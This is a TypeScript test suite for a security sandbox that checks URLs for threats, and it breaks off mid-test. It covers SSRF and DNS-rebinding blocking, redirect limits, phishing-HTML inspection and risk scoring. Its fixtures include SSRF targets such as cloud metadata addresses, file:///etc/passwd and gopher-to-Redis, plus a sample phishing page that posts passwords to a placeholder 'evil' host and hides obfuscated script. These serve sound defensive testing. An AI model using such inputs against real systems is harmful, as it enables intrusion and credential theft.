import assert from 'node:assert/strict';
import http from 'node:http';
import type { AddressInfo } from 'node:net';
import express from 'express';
import type {
  SandboxAnalysisModule,
  SandboxFinding,
  SandboxProviderResult,
  ThreatIndicator,
} from '../../src/shared/types/security.ts';
import { SecurityDetectionEngine } from '../detection/detectionEngine.ts';
import {
  DEFAULT_PROVIDER_CACHE_TTL_MS,
  ExternalThreatIntelRegistry,
  InvestigationQueryDeduplicator,
  buildProviderCacheKey,
  normalizeIndicatorValue,
  type ProviderFetchFn,
} from '../intel/providers.ts';
import { SimulatedSentinelRepository } from '../repositories/simulated/SimulatedSentinelRepository.ts';
import { createSandboxRouter } from '../routes/sandboxRoutes.ts';
import {
  generateSessionToken,
  hashSessionToken,
  SESSION_COOKIE_NAME,
} from '../auth/session.ts';
import { SentinelService } from '../services/sentinelService.ts';
import {
  analyzeCaaRecords,
  analyzeDmarcRecords,
  analyzeSpfRecords,
  classifyDnsError,
  deriveParentDomainCandidates,
  runDomainIntelligenceModule,
  type DnsRecordResolver,
} from './modules/domainIntelligence.ts';
import { runIpReputationModule } from './modules/ipReputation.ts';
import { runThreatIntelCorrelationModule } from './modules/threatIntelCorrelation.ts';
import { runGeminiSandboxAnalysis } from './geminiAnalyst.ts';
import { inspectStaticHtml } from './htmlInspector.ts';
import {
  MAX_CERT_CHAIN_DEPTH,
  defaultTlsProbe,
  evaluateCertificateValidity,
  evaluatePublicKeyStrength,
  evaluateTlsProtocolAndCipher,
  extractCertificateChain,
  runSslTlsAnalysisModule,
  validateCertificateHostname,
  type TlsHandshakeSummary,
  type TlsProbeFn,
} from './modules/sslTlsAnalyzer.ts';
import {
  evaluateHttpSecurityHeaders,
  runWebsiteInspectionModule,
} from './modules/websiteInspector.ts';
import { calculateSandboxRiskAssessment } from './riskEngine.ts';
import {
  SafeHttpError,
  createPinnedDnsLookup,
  defaultSafeHttpTransport,
  detectBinaryMagicSignature,
  isAttachmentContentDisposition,
  safeFetchStaticWebsite,
  type DnsLookupFn,
  type SafeHttpTransportFn,
} from './safeHttpClient.ts';
import { executeSandboxInvestigation } from './sandboxOrchestrator.ts';
import {
  classifyIpAddress,
  validateAndNormalizeSandboxUrl,
  type SandboxInspectionPolicy,
} from './urlValidator.ts';

interface TestResult {
  name: string;
  passed: boolean;
  error?: string;
}

const results: TestResult[] = [];

async function runTest(name: string, fn: () => Promise<void> | void) {
  try {
    await fn();
    results.push({ name, passed: true });
    console.log(`  [PASS] ${name}`);
  } catch (err) {
    const msg = err instanceof Error ? err.message : String(err);
    results.push({ name, passed: false, error: msg });
    console.error(`  [FAIL] ${name}: ${msg}`);
  }
}

const LIVE_TEST_POLICY: SandboxInspectionPolicy = {
  liveInspectionEnabled: true,
  allowedDomains: [],
  allowedPorts: [80, 443],
  maxRedirects: 3,
  maxResponseBytes: 512 * 1024,
  connectTimeoutMs: 2000,
  totalTimeoutMs: 4000,
};

async function main() {
  console.log('\n=== Querytel Sentinel — Stage 5A Zero-Day Sandbox Verification Suite ===\n');

  // 1. Valid & invalid URLs
  await runTest('1. Valid and invalid URLs', () => {
    const okHttps = validateAndNormalizeSandboxUrl('https://Example.COM:443/login?next=1#frag');
    assert.equal(okHttps.valid, true);
    assert.equal(okHttps.target?.normalizedUrl, 'https://example.com/login?next=1');
    assert.equal(okHttps.target?.port, 443);

    const okHttp = validateAndNormalizeSandboxUrl('http://portal.example.org/status');
    assert.equal(okHttp.valid, true);
    assert.equal(okHttp.target?.scheme, 'http');

    const empty = validateAndNormalizeSandboxUrl('   ');
    assert.equal(empty.valid, false);
    assert.equal(empty.errorCode, 'EMPTY_URL');

    const noScheme = validateAndNormalizeSandboxUrl('example.com/path');
    assert.equal(noScheme.valid, false);

    const creds = validateAndNormalizeSandboxUrl('https://admin:secret@example.com/login');
    assert.equal(creds.valid, false);
    assert.equal(creds.errorCode, 'EMBEDDED_CREDENTIALS');

    const badPort = validateAndNormalizeSandboxUrl('https://example.com:8443/panel');
    assert.equal(badPort.valid, false);
    assert.equal(badPort.errorCode, 'DISALLOWED_PORT');

    const controlChar = validateAndNormalizeSandboxUrl('https://example.com/a\r\nb');
    assert.equal(controlChar.valid, false);
  });

  // 2. Unsupported URL schemes
  await runTest('2. Unsupported URL schemes rejected', () => {
    const schemes = [
      'javascript:alert(1)',
      'file:///etc/passwd',
      'ftp://files.example.com/payload.bin',
      'data:text/html,<script>alert(1)</script>',
      'gopher://127.0.0.1:6379/_INFO',
    ];
    for (const url of schemes) {
      const res = validateAndNormalizeSandboxUrl(url);
      assert.equal(res.valid, false, `Expected ${url} to be rejected`);
      assert.equal(res.errorCode, 'UNSUPPORTED_SCHEME');
    }
  });

  // 3. Localhost & private IP rejection
  await runTest('3. Localhost, private RFC1918, link-local, and cloud metadata blocked', () => {
    const blockedUrls = [
      'http://localhost/',
      'http://sub.localhost/test',
      'http://127.0.0.1/',
      'http://127.0.0.2/admin',
      'http://10.0.0.5/',
      'http://172.16.10.4/',
      'http://192.168.1.1/',
      'http://169.254.169.254/latest/meta-data/',
      'http://100.64.0.1/',
      'http://0.0.0.0/',
      'http://metadata.google.internal/computeMetadata/v1/',
      'http://metadata.goog/',
      'http://printer.local/',
      'http://service.internal/',
      'http://intranet/',
    ];
    for (const url of blockedUrls) {
      const res = validateAndNormalizeSandboxUrl(url);
      assert.equal(res.valid, false, `Expected SSRF target ${url} to be blocked`);
      assert.equal(res.errorCode, 'BLOCKED_HOST_OR_IP');
    }
  });

  // 4. IPv4 & IPv6 validation + alternate IP encodings
  await runTest('4. IPv4/IPv6 validation, IPv4-mapped IPv6, and alternate IP encodings', () => {
    // Public IPv4 & IPv6 valid
    assert.equal(validateAndNormalizeSandboxUrl('https://93.184.216.34/').valid, true);
    assert.equal(validateAndNormalizeSandboxUrl('https://[2606:2800:220:1:248:1893:25c8:1946]/').valid, true);

    // Blocked IPv6 & IPv4-mapped IPv6
    const blockedV6 = [
      'http://[::1]/',
      'http://[::]/',
      'http://[fc00::1]/',
      'http://[fe80::1]/',
      'http://[ff02::1]/',
      'http://[::ffff:127.0.0.1]/',
      'http://[::ffff:169.254.169.254]/',
    ];
    for (const url of blockedV6) {
      const res = validateAndNormalizeSandboxUrl(url);
      assert.equal(res.valid, false, `Expected IPv6 SSRF target ${url} to be blocked`);
    }

    // Alternate IP encodings
    const altEncodings = [
      'http://2130706433/', // decimal 127.0.0.1
      'http://0x7f000001/', // hex 127.0.0.1
      'http://0177.0.0.1/', // octal 127.0.0.1
      'http://127.1/', // shorthand 127.0.0.1
    ];
    for (const url of altEncodings) {
      const res = validateAndNormalizeSandboxUrl(url);
      assert.equal(res.valid, false, `Expected alternate IP encoding ${url} to be rejected`);
      assert.equal(res.errorCode, 'ALTERNATE_IP_ENCODING');
    }

    assert.equal(classifyIpAddress('::ffff:7f00:1').blockedForOutbound, true);
    assert.equal(classifyIpAddress('93.184.216.34').blockedForOutbound, false);
  });

  // 5. DNS rebinding protection
  await runTest('5. DNS rebinding protection blocks IP flip before connect', async () => {
    let lookupCalls = 0;
    let transportCalled = false;
    const rebindingDns: DnsLookupFn = async () => {
      lookupCalls += 1;
      if (lookupCalls === 1) {
        return [{ address: '93.184.216.34', family: 4 }];
      }
      // Second lookup flips to cloud metadata / loopback
      return [{ address: '169.254.169.254', family: 4 }];
    };
    const mockTransport: SafeHttpTransportFn = async () => {
      transportCalled = true;
      throw new Error('Transport must NEVER be called when DNS rebinding is detected');
    };

    const res = await safeFetchStaticWebsite('https://rebind-test.example.com/', {
      policy: LIVE_TEST_POLICY,
      dnsLookup: rebindingDns,
      transport: mockTransport,
    });

    assert.equal(res.outcome, 'dns_rebinding_blocked');
    assert.equal(transportCalled, false);
    assert.equal(lookupCalls, 2);
  });

  // 6. Redirect validation
  await runTest('6. Redirect validation blocks redirect to internal/metadata IP', async () => {
    let transportCalls = 0;
    const dnsOk: DnsLookupFn = async () => [{ address: '93.184.216.34', family: 4 }];
    const redirectTransport: SafeHttpTransportFn = async () => {
      transportCalls += 1;
      return {
        statusCode: 302,
        headers: { location: 'http://169.254.169.254/latest/meta-data/' },
        bodyText: '',
        bytesRead: 0,
        contentType: 'text/plain',
        binarySkipped: false,
      };
    };

    const res = await safeFetchStaticWebsite('https://redirector.example.com/start', {
      policy: LIVE_TEST_POLICY,
      dnsLookup: dnsOk,
      transport: redirectTransport,
    });

    assert.equal(res.outcome, 'redirect_blocked');
    assert.equal(transportCalls, 1);
  });

  // 7. Redirect limits
  await runTest('7. Redirect chain exceeding maxRedirects is aborted', async () => {
    const dnsOk: DnsLookupFn = async () => [{ address: '93.184.216.34', family: 4 }];
    const loopTransport: SafeHttpTransportFn = async (params) => ({
      statusCode: 302,
      headers: { location: `https://loop.example.com/hop-${Math.random().toString(16).slice(2, 6)}` },
      bodyText: '',
      bytesRead: 0,
      contentType: 'text/html',
      binarySkipped: false,
    });

    const res = await safeFetchStaticWebsite('https://loop.example.com/start', {
      policy: { ...LIVE_TEST_POLICY, maxRedirects: 2 },
      dnsLookup: dnsOk,
      transport: loopTransport,
    });

    assert.equal(res.outcome, 'redirect_limit_exceeded');
    assert.equal(res.redirectChain.length, 3); // initial + 2 redirects -> 3rd redirect aborted
  });

  // 8. Request timeouts
  await runTest('8. Request timeouts enforced cleanly', async () => {
    const dnsOk: DnsLookupFn = async () => [{ address: '93.184.216.34', family: 4 }];
    const slowTransport: SafeHttpTransportFn = async () => {
      throw new SafeHttpError('TIMEOUT', 'Connection timed out after 200 ms.');
    };

    const res = await safeFetchStaticWebsite('https://slow.example.com/', {
      policy: { ...LIVE_TEST_POLICY, connectTimeoutMs: 200, totalTimeoutMs: 400 },
      dnsLookup: dnsOk,
      transport: slowTransport,
    });

    assert.equal(res.outcome, 'timeout');
  });

  // 9. Response size limits
  await runTest('9. Oversized response stream aborted at maxResponseBytes', async () => {
    const dnsOk: DnsLookupFn = async () => [{ address: '93.184.216.34', family: 4 }];
    const hugeTransport: SafeHttpTransportFn = async (params) => {
      throw new SafeHttpError(
        'SIZE_LIMIT_EXCEEDED',
        `Response stream exceeded maximum allowed size of ${params.maxResponseBytes} bytes.`,
      );
    };

    const res = await safeFetchStaticWebsite('https://oversized.example.com/', {
      policy: { ...LIVE_TEST_POLICY, maxResponseBytes: 1024 },
      dnsLookup: dnsOk,
      transport: hugeTransport,
    });

    assert.equal(res.outcome, 'size_limit_exceeded');
  });

  // 10. Malformed HTML parsing
  await runTest('10. Malformed HTML parsed safely without execution or crash', () => {
    const malformed = `
      <html><head><title>Verify Your Account</title>
      <meta http-equiv="refresh" content="0;url=https://evil.example/next">
      <body>
        <form action="https://collector.evil.example/steal" method="POST">
          <input type="email" name="u"><input type="password" name="p">
        <!-- intentionally unclosed form and script -->
        <script>eval(atob("YWxlcnQoMSk=")); document.write("x");
        <iframe src="https://drop.example" style="display:none" width="0" height="0"></iframe>
        <a href="https://files.example/invoice.pdf.exe">Download Invoice</a>
        <div broken="attr
    `;
    const parsed = inspectStaticHtml(malformed, 'https://phish-demo.example/login');
    assert.equal(parsed.title, 'Verify Your Account');
    assert.equal(parsed.metaRefreshTarget, 'https://evil.example/next');
    assert.equal(parsed.forms.length, 1);
    assert.equal(parsed.forms[0].hasPasswordInput, true);
    assert.equal(parsed.forms[0].isCrossOriginAction, true);
    assert.ok(parsed.inlineObfuscationHits.includes('eval()'));
    assert.ok(parsed.inlineObfuscationHits.includes('atob() base64 decode'));
    assert.equal(parsed.hiddenIframeCount, 1);
    assert.equal(parsed.suspiciousDownloadLinks.length, 1);
    assert.ok(parsed.malformedHtmlNotes.length > 0);
  });

  // 11. Missing provider API keys
  await runTest('11. Missing threat intel and Gemini API keys degrade to NOT_CONFIGURED', async () => {
    const registry = new ExternalThreatIntelRegistry();
    const vtProvider = registry.getProvider('virustotal');
    assert.ok(vtProvider);
    const vtRes = await vtProvider.lookupIndicator('https://example.com/', 'url');
    if (!process.env.VIRUSTOTAL_API_KEY) {
      assert.equal(vtRes.available, false);
      assert.equal(vtRes.errorCode, 'NOT_CONFIGURED');
    }

    const aiRes = await runGeminiSandboxAnalysis(
      {
        target: validateAndNormalizeSandboxUrl('https://example.com/').target!,
        modules: [],
        findings: [],
        providerResults: [],
        riskAssessment: calculateSandboxRiskAssessment({
          modules: [],
          findings: [],
          providerResults: [],
        }),
      },
      { apiKey: '' },
    );
    assert.equal(aiRes.status, 'not_configured');
    assert.equal(aiRes.provenance, 'AI_GENERATED');
  });

  // 12. Provider / AI errors degrade gracefully
  await runTest('12. AI provider upstream error handled cleanly without fabricating output', async () => {
    const aiErr = await runGeminiSandboxAnalysis(
      {
        target: validateAndNormalizeSandboxUrl('https://example.com/').target!,
        modules: [],
        findings: [],
        providerResults: [],
        riskAssessment: calculateSandboxRiskAssessment({
          modules: [],
          findings: [],
          providerResults: [],
        }),
      },
      {
        generateFn: async () => {
          throw new Error('Simulated 503 upstream failure');
        },
      },
    );
    assert.equal(aiErr.status, 'error');
    assert.equal(aiErr.provenance, 'AI_GENERATED');
    assert.ok(aiErr.errorMessage?.includes('503'));
  });

  // 13 & 14. Risk score boundaries, provenance weighting, missing evidence != safe, conflicting evidence
  await runTest('13 & 14. Risk score boundaries, provenance separation, and conflict handling', () => {
    const now = new Date().toISOString();
    const makeFinding = (
      id: string,
      severity: SandboxFinding['severity'],
      provenance: SandboxFinding['provenance'],
      source: string,
    ): SandboxFinding => ({
      id,
      moduleId: 'threat_intel_correlation',
      title: `${severity} finding from ${provenance}`,
      description: 'Test finding',
      severity,
      confidence: 90,
      evidence: [
        {
          id: `EV-${id}`,
          type: 'threat_intel_match',
          label: 'Test',
          value: 'match',
          detail: 'detail',
          provenance,
          reliability: 'high',
          collectedAt: now,
        },
      ],
      source,
      provenance,
      timestamp: now,
      analysisStatus: provenance === 'SIMULATED' ? 'simulated' : 'completed',
    });

    const unavailableMod: SandboxAnalysisModule = {
      moduleId: 'website_inspection',
      name: 'Website Inspection',
      status: 'unavailable',
      provenance: 'LOCAL_TELEMETRY',
      startedAt: now,
      completedAt: now,
      summary: 'Disabled by policy',
      limitations: ['Not inspected'],
      findings: [],
    };

    // Simulated vs External Intel weight difference
    const simRisk = calculateSandboxRiskAssessment({
      modules: [unavailableMod],
      findings: [makeFinding('1', 'high', 'SIMULATED', 'SimFeed')],
      providerResults: [],
    });
    const extRisk = calculateSandboxRiskAssessment({
      modules: [unavailableMod],
      findings: [makeFinding('2', 'high', 'EXTERNAL_THREAT_INTEL', 'VirusTotal')],
      providerResults: [],
    });
    assert.ok(extRisk.score > simRisk.score, 'External intel must outweigh simulated signal');
    assert.ok(
      simRisk.limitations.some((l) => l.includes('NEVER treated as proof')),
      'Missing evidence must never be treated as proof of safety',
    );

    // AI_GENERATED contributes 0 to numeric score
    const aiOnlyRisk = calculateSandboxRiskAssessment({
      modules: [unavailableMod],
      findings: [makeFinding('3', 'critical', 'AI_GENERATED', 'Gemini')],
      providerResults: [],
    });
    assert.equal(aiOnlyRisk.score, 0);

    // Conflicting evidence recorded and dampened
    const cleanProvider: SandboxProviderResult = {
      providerId: 'virustotal',
      providerName: 'VirusTotal',
      queriedValue: 'https://example.com/',
      indicatorType: 'url',
      status: 'available',
      provenance: 'EXTERNAL_THREAT_INTEL',
      reputation: 'clean',
      reputationScore: 0,
      confidence: 85,
      summary: 'Clean',
      retrievedAt: now,
    };
    const conflictRisk = calculateSandboxRiskAssessment({
      modules: [unavailableMod],
      findings: [makeFinding('4', 'critical', 'EXTERNAL_THREAT_INTEL', 'URLhaus')],
      providerResults: [cleanProvider],
    });
    assert.ok(conflictRisk.conflictingEvidenceNotes.length > 0);

    // Upper clamp at 100
    const maxed = calculateSandboxRiskAssessment({
      modules: [],
      findings: [
        makeFinding('a', 'critical', 'EXTERNAL_THREAT_INTEL', 'Src1'),
        makeFinding('b', 'critical', 'EXTERNAL_THREAT_INTEL', 'Src2'),
        makeFinding('c', 'critical', 'EXTERNAL_THREAT_INTEL', 'Src3'),
        makeFinding('d', 'critical', 'LOCAL_TELEMETRY', 'Src4'),
      ],
      providerResults: [],
    });
    assert.equal(maxed.score, 100);
    assert.equal(maxed.classification, 'Critical');
  });

  // 15 & 16. Service-level Incident linking + Audit logging + Duplicate prevention
  await runTest('15 & 16. Investigation lifecycle, duplicate check, incident linking, and audit logging', async () => {
    const repo = new SimulatedSentinelRepository();
    const service = new SentinelService(repo, new SecurityDetectionEngine());

    const created = await service.createSandboxInvestigation({
      url: 'https://verify-account.example.org/signin/invoice.pdf.exe',
      runImmediately: true,
      allowExternalProviders: false,
      allowAiAnalysis: false,
      notes: 'Stage 5A unit verification sample',
    });

    assert.ok(created.investigation.id.startsWith('SBX-INV-'));
    assert.ok(created.investigation.riskAssessment !== null);
    assert.ok(created.investigation.findings.length >= 2);
    assert.equal(created.investigation.modules.length, 7); // 6 core + ai_explanation

    // Duplicate check returns 409
    let dupStatus = 0;
    try {
      await service.createSandboxInvestigation({
        url: 'https://verify-account.example.org/signin/invoice.pdf.exe',
      });
    } catch (err) {
      dupStatus = (err as { statusCode?: number }).statusCode ?? 0;
    }
    assert.equal(dupStatus, 409);

    // Link to existing incident SIM-INC-2026-013
    const linked = await service.linkSandboxInvestigationToIncident(created.investigation.id, {
      incidentId: 'SIM-INC-2026-013',
      note: 'Correlated phishing lure URL',
    });
    assert.equal(linked.investigation.linkedIncidentId, 'SIM-INC-2026-013');
    assert.equal(linked.linkedIncident?.id, 'SIM-INC-2026-013');

    // Verify audit logs created for all 3 actions
    const auditActions = new Set(linked.relatedAuditLogs.map((l) => l.action));
    assert.ok(auditActions.has('sandbox.investigation.created'));
    assert.ok(auditActions.has('sandbox.investigation.analyzed'));
    assert.ok(auditActions.has('sandbox.investigation.incident_linked'));
  });

  // 17 & 18. Live HTTP API verification (if server is running on port 3000)
  const baseUrl = process.env.TEST_BASE_URL ?? 'http://127.0.0.1:3000';
  let serverReachable = false;
  try {
    const health = await fetch(`${baseUrl}/api/v1/health`);
    serverReachable = health.ok;
  } catch {
    serverReachable = false;
  }

  if (serverReachable) {
    await runTest('17. Live HTTP API validation (400 invalid params, SSRF block, 201 create, 409 duplicate)', async () => {
      // GET list
      const listRes = await fetch(`${baseUrl}/api/sandbox/investigations`);
      assert.equal(listRes.status, 200);
      const listJson = (await listRes.json()) as { ok: boolean; data: { investigations: unknown[] } };
      assert.equal(listJson.ok, true);
      assert.ok(listJson.data.investigations.length >= 1);

      // Invalid status filter -> 400
      const badFilter = await fetch(`${baseUrl}/api/sandbox/investigations?status=invalid_state`);
      assert.equal(badFilter.status, 400);

      // SSRF payload -> 400
      const ssrfRes = await fetch(`${baseUrl}/api/sandbox/investigations`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: 'http://169.254.169.254/latest/meta-data/' }),
      });
      assert.equal(ssrfRes.status, 400);

      // Missing url -> 400
      const emptyRes = await fetch(`${baseUrl}/api/sandbox/investigations`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({}),
      });
      assert.equal(emptyRes.status, 400);

      // Valid create -> 201
      const uniqueUrl = `https://stage5a-api-test-${Date.now()}.example.org/login/payload.pdf.exe`;
      const createRes = await fetch(`${baseUrl}/api/sandbox/investigations`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          url: uniqueUrl,
          allowExternalProviders: false,
          allowAiAnalysis: false,
        }),
      });
      assert.equal(createRes.status, 201);
      const createJson = (await createRes.json()) as {
        ok: boolean;
        data: { investigation: { id: string } };
      };
      const invId = createJson.data.investigation.id;

      // Duplicate -> 409
      const dupRes = await fetch(`${baseUrl}/api/sandbox/investigations`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ url: uniqueUrl }),
      });
      assert.equal(dupRes.status, 409);

      // Re-analyze -> 200
      const analyzeRes = await fetch(`${baseUrl}/api/sandbox/investigations/${invId}/analyze`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ allowExternalProviders: false, allowAiAnalysis: false }),
      });
      assert.equal(analyzeRes.status, 200);

      // Link to incident -> 200
      const linkRes = await fetch(`${baseUrl}/api/sandbox/investigations/${invId}/link-incident`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ incidentId: 'SIM-INC-2026-013', note: 'Live API link check' }),
      });
      assert.equal(linkRes.status, 200);
    });

    await runTest('18. Live HTTP API unknown investigation and incident IDs return 404', async () => {
      const notFoundGet = await fetch(`${baseUrl}/api/sandbox/investigations/SBX-INV-999999`);
      assert.equal(notFoundGet.status, 404);

      const notFoundAnalyze = await fetch(
        `${baseUrl}/api/sandbox/investigations/SBX-INV-999999/analyze`,
        { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: '{}' },
      );
      assert.equal(notFoundAnalyze.status, 404);

      const notFoundLink = await fetch(
        `${baseUrl}/api/sandbox/investigations/SBX-INV-1001/link-incident`,
        {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ incidentId: 'INC-DOES-NOT-EXIST' }),
        },
      );
      assert.equal(notFoundLink.status, 404);

      const badIdFormat = await fetch(`${baseUrl}/api/sandbox/investigations/invalid$id!`);
      assert.equal(badIdFormat.status, 400);
    });

    await runTest('21. Stage 5B Live HTTP: verdict filters, report preview, PDF/CSV export, and audit logging', async () => {
      const beforeDetailRes = await fetch(`${baseUrl}/api/sandbox/investigations/SBX-INV-1001`);
      const beforeDetailJson = (await beforeDetailRes.json()) as {
        data: { relatedAuditLogs: Array<{ action: string }> };
      };
      const beforeGenerated = beforeDetailJson.data.relatedAuditLogs.filter(
        (a) => a.action === 'sandbox.report.generated',
      ).length;
      const beforeExported = beforeDetailJson.data.relatedAuditLogs.filter(
        (a) => a.action === 'sandbox.report.exported',
      ).length;

      // Valid verdict filter
      const verdictOk = await fetch(`${baseUrl}/api/sandbox/investigations?verdict=inconclusive`);
      assert.equal(verdictOk.status, 200);
      const verdictJson = (await verdictOk.json()) as {
        ok: boolean;
        data: { investigations: Array<{ id: string; verdict: string }> };
      };
      assert.equal(verdictJson.ok, true);
      assert.ok(verdictJson.data.investigations.every((i) => i.verdict === 'inconclusive'));

      // Invalid verdict filter -> 400
      const verdictBad = await fetch(`${baseUrl}/api/sandbox/investigations?verdict=not_a_verdict`);
      assert.equal(verdictBad.status, 400);

      // Report preview -> 200
      const previewRes = await fetch(`${baseUrl}/api/sandbox/investigations/SBX-INV-1001/report`);
      assert.equal(previewRes.status, 200);
      const previewJson = (await previewRes.json()) as {
        ok: boolean;
        data: {
          investigationId: string;
          verdict: string;
          exportReport: { tables: unknown[]; keyMetrics: unknown[] };
        };
      };
      assert.equal(previewJson.data.investigationId, 'SBX-INV-1001');
      assert.ok(previewJson.data.exportReport.tables.length >= 3);

      // PDF export -> 200 + %PDF-1.4 header
      const pdfRes = await fetch(
        `${baseUrl}/api/sandbox/investigations/SBX-INV-1001/report/export`,
        {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ format: 'pdf' }),
        },
      );
      assert.equal(pdfRes.status, 200);
      assert.ok(pdfRes.headers.get('content-type')?.includes('application/pdf'));
      assert.ok(pdfRes.headers.get('content-disposition')?.includes('.pdf'));
      const pdfBytes = new Uint8Array(await pdfRes.arrayBuffer());
      const pdfPrefix = Buffer.from(pdfBytes.slice(0, 8)).toString('ascii');
      assert.ok(pdfPrefix.startsWith('%PDF-1.4'), `Unexpected PDF header: ${pdfPrefix}`);

      // CSV export -> 200 + text/csv
      const csvRes = await fetch(
        `${baseUrl}/api/sandbox/investigations/SBX-INV-1001/report/export`,
        {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ format: 'csv' }),
        },
      );
      assert.equal(csvRes.status, 200);
      assert.ok(csvRes.headers.get('content-type')?.includes('text/csv'));
      const csvText = await csvRes.text();
      assert.ok(csvText.includes('SBX-INV-1001'));

      // Invalid export format -> 400
      const badExport = await fetch(
        `${baseUrl}/api/sandbox/investigations/SBX-INV-1001/report/export`,
        {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ format: 'xlsx' }),
        },
      );
      assert.equal(badExport.status, 400);

      // Stage 7.4G: GET report previews do not write permanent audit_logs rows; explicit POST exports do.
      const detailRes = await fetch(`${baseUrl}/api/sandbox/investigations/SBX-INV-1001`);
      const detailJson = (await detailRes.json()) as {
        data: { relatedAuditLogs: Array<{ action: string }> };
      };
      const afterGenerated = detailJson.data.relatedAuditLogs.filter(
        (a) => a.action === 'sandbox.report.generated',
      ).length;
      const afterExported = detailJson.data.relatedAuditLogs.filter(
        (a) => a.action === 'sandbox.report.exported',
      ).length;
      assert.equal(afterGenerated, beforeGenerated);
      assert.equal(afterExported, beforeExported + 2);
    });

    await runTest('22. Preserved legacy /api/v1/sandbox queue & Incident detail linkedSandboxInvestigations', async () => {
      const allLegacy = await fetch(`${baseUrl}/api/v1/sandbox`);
      assert.equal(allLegacy.status, 200);
      const allJson = (await allLegacy.json()) as { data: Array<{ id: string; verdict: string }> };
      assert.ok(allJson.data.length >= 3);

      for (const v of ['malicious', 'suspicious', 'benign']) {
        const res = await fetch(`${baseUrl}/api/v1/sandbox?verdict=${v}`);
        assert.equal(res.status, 200);
        const j = (await res.json()) as { data: Array<{ verdict: string }> };
        assert.ok(j.data.every((item) => item.verdict === v));
      }

      const incDetailRes = await fetch(`${baseUrl}/api/v1/incidents/SIM-INC-2026-013`);
      assert.equal(incDetailRes.status, 200);
      const incJson = (await incDetailRes.json()) as {
        data: { linkedSandboxInvestigations?: Array<{ id: string }> };
      };
      assert.ok(
        incJson.data.linkedSandboxInvestigations?.some((s) => s.id === 'SBX-INV-1001'),
        'Incident SIM-INC-2026-013 should expose linked SBX-INV-1001',
      );
    });

    await runTest('23. Regression smoke check across all 6 existing SOC modules', async () => {
      const endpoints = [
        '/api/v1/overview',
        '/api/v1/detections',
        '/api/v1/incidents',
        '/api/v1/intelligence/workspace',
        '/api/v1/analytics',
        '/api/v1/audit/explorer',
      ];
      for (const ep of endpoints) {
        const res = await fetch(`${baseUrl}${ep}`);
        assert.equal(res.status, 200, `Expected 200 from ${ep}, got ${res.status}`);
      }
    });
  } else {
    console.log('  [INFO] Live HTTP server not reachable at ' + baseUrl + '; skipped live HTTP checks.');
  }

  // 19. Stage 5B Deterministic Verdict Rules (unit tests — run regardless of HTTP server)
  await runTest('19. Stage 5B deterministic verdict rules (never falsely benign when evidence missing)', () => {
    const now = new Date().toISOString();
    const makeMod = (
      moduleId: SandboxAnalysisModule['moduleId'],
      status: SandboxAnalysisModule['status'],
    ): SandboxAnalysisModule => ({
      moduleId,
      name: moduleId,
      status,
      provenance: 'LOCAL_TELEMETRY',
      startedAt: now,
      completedAt: now,
      summary: 'Test module',
      limitations: status === 'unavailable' ? ['Unavailable'] : [],
      findings: [],
    });

    // Case A: Score 0 with unavailable modules MUST be inconclusive, NEVER benign
    const partialClean = calculateSandboxRiskAssessment({
      modules: [
        makeMod('url_scanner', 'completed'),
        makeMod('domain_intelligence', 'unavailable'),
        makeMod('ssl_tls_analysis', 'unavailable'),
        makeMod('ip_reputation', 'unavailable'),
        makeMod('website_inspection', 'unavailable'),
        makeMod('threat_intel_correlation', 'completed'),
      ],
      findings: [],
      providerResults: [],
    });
    assert.equal(partialClean.score, 0);
    assert.equal(partialClean.verdict, 'inconclusive');

    // Case B: Score 0 with all 6 modules completed cleanly -> benign
    const fullClean = calculateSandboxRiskAssessment({
      modules: [
        makeMod('url_scanner', 'completed'),
        makeMod('domain_intelligence', 'completed'),
        makeMod('ssl_tls_analysis', 'completed'),
        makeMod('ip_reputation', 'completed'),
        makeMod('website_inspection', 'completed'),
        makeMod('threat_intel_correlation', 'completed'),
      ],
      findings: [],
      providerResults: [
        {
          providerId: 'virustotal',
          providerName: 'VirusTotal',
          queriedValue: 'https://clean.example.org/',
          indicatorType: 'url',
          status: 'available',
          provenance: 'EXTERNAL_THREAT_INTEL',
          reputation: 'clean',
          reputationScore: 0,
          confidence: 90,
          summary: 'Clean across engines',
          retrievedAt: now,
        },
      ],
    });
    assert.equal(fullClean.score, 0);
    assert.equal(fullClean.verdict, 'benign');

    // Case C: Corroborated high/critical findings -> malicious
    const makeHighFinding = (id: string, source: string): SandboxFinding => ({
      id,
      moduleId: 'threat_intel_correlation',
      title: 'Confirmed phishing payload',
      description: 'Matched external threat intel',
      severity: 'critical',
      confidence: 92,
      evidence: [
        {
          id: `EV-${id}`,
          type: 'threat_intel_match',
          label: 'TI Match',
          value: 'malicious',
          detail: 'Matched feed',
          provenance: 'EXTERNAL_THREAT_INTEL',
          reliability: 'high',
          collectedAt: now,
        },
      ],
      source,
      provenance: 'EXTERNAL_THREAT_INTEL',
      timestamp: now,
      analysisStatus: 'completed',
    });

    const maliciousRisk = calculateSandboxRiskAssessment({
      modules: [
        makeMod('url_scanner', 'completed'),
        makeMod('threat_intel_correlation', 'completed'),
      ],
      findings: [
        makeHighFinding('M1', 'VirusTotal'),
        makeHighFinding('M2', 'URLhaus'),
      ],
      providerResults: [],
    });
    assert.ok(maliciousRisk.score >= 70);
    assert.equal(maliciousRisk.verdict, 'malicious');
  });

  // 20. Stage 5B Service-level Report Preview & PDF/CSV Export + Audit Logs
  await runTest('20. Stage 5B service report generation, PDF/CSV export, and audit persistence', async () => {
    const repo = new SimulatedSentinelRepository();
    const service = new SentinelService(repo, new SecurityDetectionEngine());

    const preview = await service.getSandboxInvestigationReport('SBX-INV-1001');
    assert.equal(preview.investigationId, 'SBX-INV-1001');
    assert.ok(preview.exportReport.tables.length >= 3);

    const pdf = await service.exportSandboxInvestigationReport('SBX-INV-1001', 'pdf');
